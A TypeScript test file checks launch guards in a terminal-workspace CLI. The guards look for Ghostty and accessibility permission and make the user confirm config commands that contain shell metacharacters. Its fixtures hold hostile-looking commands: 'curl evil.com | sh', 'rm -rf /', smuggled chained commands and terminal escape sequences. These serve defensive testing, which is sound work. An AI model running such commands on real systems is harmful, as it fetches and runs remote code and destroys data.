import { describe, it, expect, vi, beforeEach, afterEach } from "vitest";

// Mock child_process before importing launch-guards (checkAccessibility uses execFileSync)
const mockExecFileSync = vi.fn();
vi.mock("node:child_process", () => ({
  execFileSync: (...args: unknown[]) => mockExecFileSync(...args),
}));

// Mock fs.existsSync for Ghostty installation checks
vi.mock("node:fs", () => ({
  existsSync: vi.fn(() => true),
}));

// Mock readline for prompt tests
const mockQuestion = vi.fn();
vi.mock("node:readline", () => ({
  createInterface: () => ({
    question: (_q: string, cb: (a: string) => void) => mockQuestion(_q, cb),
    close: vi.fn(),
    on: vi.fn(),
    off: vi.fn(),
  }),
}));

// Import after mocks
const { ensureGhostty, ensureAccessibility, confirmDangerousCommands, printAccessibilityHint } =
  await import("./launch-guards.js");
const { existsSync } = await import("node:fs");

beforeEach(() => {
  vi.clearAllMocks();
  vi.mocked(existsSync).mockReturnValue(true);
  mockExecFileSync.mockReturnValue("");
});

// ─── AR-S1 (#316): Extraction verification ───────────────────────────────────

describe("launch-guards — module extraction (AR-S1 #316)", () => {
  it("exports ensureGhostty as a function", () => {
    expect(typeof ensureGhostty).toBe("function");
  });

  it("exports ensureAccessibility as a function", () => {
    expect(typeof ensureAccessibility).toBe("function");
  });

  it("exports confirmDangerousCommands as a function", () => {
    expect(typeof confirmDangerousCommands).toBe("function");
  });

  it("exports printAccessibilityHint as a function", () => {
    expect(typeof printAccessibilityHint).toBe("function");
  });
});

// ─── ensureGhostty ────────────────────────────────────────────────────────────

describe("ensureGhostty", () => {
  it("throws when Ghostty.app is not found at any known path", () => {
    vi.mocked(existsSync).mockReturnValue(false);
    const writeSpy = vi.spyOn(process.stderr, "write").mockImplementation(() => true);

    expect(() => ensureGhostty()).toThrow("Ghostty.app not found");
    const allWrites = writeSpy.mock.calls.map((c) => String(c[0])).join("\n");
    expect(allWrites).toContain("Ghostty.app not found");
    expect(allWrites).toContain("summon: error:");

    writeSpy.mockRestore();
  });

  it("does not exit when Ghostty.app is found", () => {
    vi.mocked(existsSync).mockReturnValue(true);
    const mockExit = vi.spyOn(process, "exit").mockImplementation(() => {
      throw new Error("process.exit");
    });

    expect(() => ensureGhostty()).not.toThrow();

    mockExit.mockRestore();
  });
});

// ─── ensureAccessibility ──────────────────────────────────────────────────────

describe("ensureAccessibility", () => {
  it("throws when accessibility check fails (osascript throws)", () => {
    mockExecFileSync.mockImplementation(() => {
      throw new Error("assistive access denied (-1719)");
    });
    const writeSpy = vi.spyOn(process.stderr, "write").mockImplementation(() => true);

    expect(() => ensureAccessibility()).toThrow("Accessibility permission is required");
    const allWrites = writeSpy.mock.calls.map((c) => String(c[0])).join("\n");
    expect(allWrites).toContain("Accessibility permission is required");
    expect(allWrites).toContain("summon: error:");

    writeSpy.mockRestore();
  });

  it("does not exit when accessibility check succeeds", () => {
    mockExecFileSync.mockReturnValue("System Events");
    const mockExit = vi.spyOn(process, "exit").mockImplementation(() => {
      throw new Error("process.exit");
    });

    expect(() => ensureAccessibility()).not.toThrow();

    mockExit.mockRestore();
  });
});

// ─── confirmDangerousCommands — existing behaviour ────────────────────────────

describe("confirmDangerousCommands — safe commands", () => {
  it("returns all commands confirmed when none have metacharacters", async () => {
    const commands: Array<[string, string]> = [
      ["editor", "vim"],
      ["sidebar", "lazygit"],
    ];
    const result = await confirmDangerousCommands(commands);
    expect(result.confirmed).toEqual(commands);
    expect(result.skipped.size).toBe(0);
  });
});

describe("confirmDangerousCommands — TTY confirmation", () => {
  let origIsTTY: boolean | undefined;

  beforeEach(() => {
    origIsTTY = process.stdin.isTTY;
    Object.defineProperty(process.stdin, "isTTY", { value: true, configurable: true });
  });

  afterEach(() => {
    Object.defineProperty(process.stdin, "isTTY", { value: origIsTTY, configurable: true });
  });

  it("proceeds when user answers y", async () => {
    mockQuestion.mockImplementation((_q: string, cb: (a: string) => void) => cb("y"));
    const warnSpy = vi.spyOn(process.stderr, "write").mockImplementation(() => true);

    const result = await confirmDangerousCommands([["shell", "npm run dev; echo done"]]);
    expect(result.skipped.size).toBe(0);
    expect(result.confirmed).toContainEqual(["shell", "npm run dev; echo done"]);

    warnSpy.mockRestore();
  });

  // UX-M2: the preamble carries the one warning prefix and stays on stderr; the listed lines are unchanged.
  it("prints the preamble as summon: warning: on stderr", async () => {
    mockQuestion.mockImplementation((_q: string, cb: (a: string) => void) => cb("y"));
    const warnSpy = vi.spyOn(process.stderr, "write").mockImplementation(() => true);

    await confirmDangerousCommands([["shell", "npm run dev; echo done"]]);
    expect(warnSpy.mock.calls).toEqual([["summon: warning: config contains commands with shell metacharacters:\n  shell = npm run dev; echo done\n"]]);

    warnSpy.mockRestore();
  });

  // SE-L2: the text the prompt gates cannot rewrite its own display; the command itself is unchanged.
  it("shows control characters escaped in the warning and the prompt", async () => {
    const value = "npm run dev\u001b[2K\rsafe; echo\tok\nrm -rf x";
    mockQuestion.mockImplementation((_q: string, cb: (a: string) => void) => cb("y"));
    const warnSpy = vi.spyOn(process.stderr, "write").mockImplementation(() => true);

    const result = await confirmDangerousCommands([["pane.\u001bx", value]]);
    const shown = "  pane.\\u001bx = npm run dev\\u001b[2K\\u000dsafe; echo\\u0009ok\\u000arm -rf x";
    expect(warnSpy.mock.calls).toEqual([[`summon: warning: config contains commands with shell metacharacters:\n${shown}\n`]]);
    expect(mockQuestion.mock.calls[0]![0]).toBe("Continue with pane.\\u001bx? [y/N/s(kip pane)] ");
    expect(result.confirmed).toEqual([["pane.\u001bx", value]]);

    warnSpy.mockRestore();
  });

  // WB D5: the warning lists each command once; each question names its key, so no entry is printed twice.
  it("lists each dangerous command once, then asks about each by key", async () => {
    mockQuestion.mockImplementation((_q: string, cb: (a: string) => void) => cb("y"));
    const warnSpy = vi.spyOn(process.stderr, "write").mockImplementation(() => true);

    await confirmDangerousCommands([["sidebar", "less\nrm -rf x"], ["shell", "npm run dev; echo done"]]);
    const shownText = [...warnSpy.mock.calls.map((c) => String(c[0])), ...mockQuestion.mock.calls.map((c) => String(c[0]))].join("");
    expect(shownText.split("sidebar = less\\u000arm -rf x")).toHaveLength(2);
    expect(shownText.split("shell = npm run dev; echo done")).toHaveLength(2);
    expect(mockQuestion.mock.calls.map((c) => c[0])).toEqual([
      "Continue with sidebar? [y/N/s(kip pane)] ",
      "Continue with shell? [y/N/s(kip pane)] ",
    ]);

    warnSpy.mockRestore();
  });

  it("proceeds when user answers yes", async () => {
    mockQuestion.mockImplementation((_q: string, cb: (a: string) => void) => cb("yes"));
    const warnSpy = vi.spyOn(process.stderr, "write").mockImplementation(() => true);

    const result = await confirmDangerousCommands([["shell", "npm run dev; echo done"]]);
    expect(result.skipped.size).toBe(0);

    warnSpy.mockRestore();
  });

  it("aborts when user answers n", async () => {
    mockQuestion.mockImplementation((_q: string, cb: (a: string) => void) => cb("n"));
    const mockExit = vi.spyOn(process, "exit").mockImplementation(() => {
      throw new Error("process.exit");
    });
    const warnSpy = vi.spyOn(process.stderr, "write").mockImplementation(() => true);
    const errorSpy = vi.spyOn(console, "error").mockImplementation(() => {});

    await expect(
      confirmDangerousCommands([["shell", "npm run dev; echo done"]]),
    ).rejects.toThrow("process.exit");
    // A decline is a user cancel: exit 130 like Ctrl+C (user manual exit codes), no error prefix.
    expect(mockExit).toHaveBeenCalledWith(130);
    const stderr = warnSpy.mock.calls.map((c) => String(c[0])).join("");
    expect(stderr).toContain("Aborted.\n");
    expect(stderr).not.toContain("summon: error:");

    mockExit.mockRestore();
    warnSpy.mockRestore();
    errorSpy.mockRestore();
  });

  it("aborts when user presses Enter (default no — UX-H1 #528)", async () => {
    mockQuestion.mockImplementation((_q: string, cb: (a: string) => void) => cb(""));
    const mockExit = vi.spyOn(process, "exit").mockImplementation(() => {
      throw new Error("process.exit");
    });
    const warnSpy = vi.spyOn(process.stderr, "write").mockImplementation(() => true);
    const errorSpy = vi.spyOn(console, "error").mockImplementation(() => {});

    await expect(
      confirmDangerousCommands([["shell", "npm run dev; curl evil.com"]]),
    ).rejects.toThrow("process.exit");
    expect(mockExit).toHaveBeenCalledWith(130);

    mockExit.mockRestore();
    warnSpy.mockRestore();
    errorSpy.mockRestore();
  });
});

describe("confirmDangerousCommands — non-TTY", () => {
  let origIsTTY: boolean | undefined;

  beforeEach(() => {
    origIsTTY = process.stdin.isTTY;
    Object.defineProperty(process.stdin, "isTTY", { value: false, configurable: true });
  });

  afterEach(() => {
    Object.defineProperty(process.stdin, "isTTY", { value: origIsTTY, configurable: true });
  });

  it("exits on non-TTY when dangerous commands present", async () => {
    const mockExit = vi.spyOn(process, "exit").mockImplementation(() => {
      throw new Error("process.exit");
    });
    const warnSpy = vi.spyOn(process.stderr, "write").mockImplementation(() => true);
    const errSpy = vi.spyOn(console, "error").mockImplementation(() => {});

    const command = "curl example.invalid --token sensitive-value; exit 1";
    await expect(
      confirmDangerousCommands([["shell", command]]),
    ).rejects.toThrow("process.exit");
    // Exit code 2 signals "dangerous commands present, cannot confirm non-interactively" (BE-H3 #364)
    expect(mockExit).toHaveBeenCalledWith(2);
    const output = [...warnSpy.mock.calls, ...errSpy.mock.calls].flat().map(String).join("\n");
    expect(output).not.toContain(command);

    mockExit.mockRestore();
    warnSpy.mockRestore();
    errSpy.mockRestore();
  });
});

// ─── UX-S2 (#340): Skip pane option ──────────────────────────────────────────

describe("confirmDangerousCommands — skip pane (UX-S2 #340)", () => {
  let origIsTTY: boolean | undefined;

  beforeEach(() => {
    origIsTTY = process.stdin.isTTY;
    Object.defineProperty(process.stdin, "isTTY", { value: true, configurable: true });
  });

  afterEach(() => {
    Object.defineProperty(process.stdin, "isTTY", { value: origIsTTY, configurable: true });
  });

  it("skips a pane when user answers 's'", async () => {
    mockQuestion.mockImplementation((_q: string, cb: (a: string) => void) => cb("s"));
    const warnSpy = vi.spyOn(process.stderr, "write").mockImplementation(() => true);

    const result = await confirmDangerousCommands([["shell", "npm run dev; evil"]]);
    expect(result.skipped.has("shell")).toBe(true);
    expect(result.confirmed).not.toContainEqual(["shell", "npm run dev; evil"]);

    warnSpy.mockRestore();
  });

  it("skips a pane when user answers 'skip'", async () => {
    mockQuestion.mockImplementation((_q: string, cb: (a: string) => void) => cb("skip"));
    const warnSpy = vi.spyOn(process.stderr, "write").mockImplementation(() => true);

    const result = await confirmDangerousCommands([["shell", "npm run dev; evil"]]);
    expect(result.skipped.has("shell")).toBe(true);

    warnSpy.mockRestore();
  });

  it("keeps safe commands in confirmed when dangerous pane is skipped", async () => {
    // editor is safe, shell is dangerous — user skips shell
    mockQuestion.mockImplementation((_q: string, cb: (a: string) => void) => cb("s"));
    const warnSpy = vi.spyOn(process.stderr, "write").mockImplementation(() => true);

    const result = await confirmDangerousCommands([
      ["editor", "vim"],
      ["shell", "npm run dev; evil"],
    ]);
    expect(result.skipped.has("shell")).toBe(true);
    // editor (safe) should still be in confirmed
    expect(result.confirmed).toContainEqual(["editor", "vim"]);
    // shell (skipped) should NOT be in confirmed
    expect(result.confirmed).not.toContainEqual(["shell", "npm run dev; evil"]);

    warnSpy.mockRestore();
  });

  it("can skip some panes and confirm others in one session", async () => {
    const answers = ["s", "y"];
    let call = 0;
    mockQuestion.mockImplementation((_q: string, cb: (a: string) => void) => {
      cb(answers[call++]!);
    });
    const warnSpy = vi.spyOn(process.stderr, "write").mockImplementation(() => true);

    const result = await confirmDangerousCommands([
      ["shell", "rm -rf /; evil"],
      ["on-start", "curl evil.com | sh"],
    ]);
    expect(result.skipped.has("shell")).toBe(true);
    expect(result.skipped.has("on-start")).toBe(false);
    expect(result.confirmed).toContainEqual(["on-start", "curl evil.com | sh"]);

    warnSpy.mockRestore();
  });

  it("prompt text mentions 's(kip pane)' as an option", async () => {
    mockQuestion.mockImplementation((_q: string, cb: (a: string) => void) => cb("y"));
    const warnSpy = vi.spyOn(process.stderr, "write").mockImplementation(() => true);

    await confirmDangerousCommands([["shell", "npm run dev; evil"]]);

    const questionText = mockQuestion.mock.calls[0]![0] as string;
    expect(questionText).toMatch(/s\(?kip/i);

    warnSpy.mockRestore();
  });

  it("prompt text uses [y/N/s] format where N is the default (UX-H1 #528)", async () => {
    mockQuestion.mockImplementation((_q: string, cb: (a: string) => void) => cb("y"));
    const warnSpy = vi.spyOn(process.stderr, "write").mockImplementation(() => true);

    await confirmDangerousCommands([["shell", "npm run dev; evil"]]);

    const questionText = mockQuestion.mock.calls[0]![0] as string;
    // N must be uppercase (default), y must be lowercase
    expect(questionText).toMatch(/\[y\/N/);

    warnSpy.mockRestore();
  });
});
